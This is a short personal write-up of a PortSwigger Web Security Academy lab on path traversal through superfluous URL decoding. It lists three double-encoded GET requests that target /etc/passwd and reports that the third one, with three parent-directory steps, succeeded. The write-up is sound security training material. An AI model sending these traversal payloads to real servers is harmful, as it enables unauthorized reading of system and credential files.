> **Platform:** PortSwigger Web Security Academy  
> **Module:** Path Traversal
> **Lab:** File path traversal, traversal sequences stripped with superfluous URL-decode
> **Link:** https://portswigger.net/web-security/file-path-traversal/lab-superfluous-url-decode
> **Goal:** Exploit a path traversal vulnerability by double encoding the input. 
---

## Methodology
1. I tested different payloads, for single encoded, double encoded, nested, parent and root traversals.
It returned 400 for every payload.

2. Since the lab targets the superfluous URL decoding vulnerability, I tested its payloads.
```
GET /image?filename=%252e%252e%252fetc%252fpasswd HTTP/

GET /image?filename=%252e%252e%252f%252e%252e%252fetc%252fpasswd HTTP/

GET /image?filename=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd HTTP/
```

Targetting different parental paths one by one, the last payload succeeded. 
![successful payload](images/1.png)
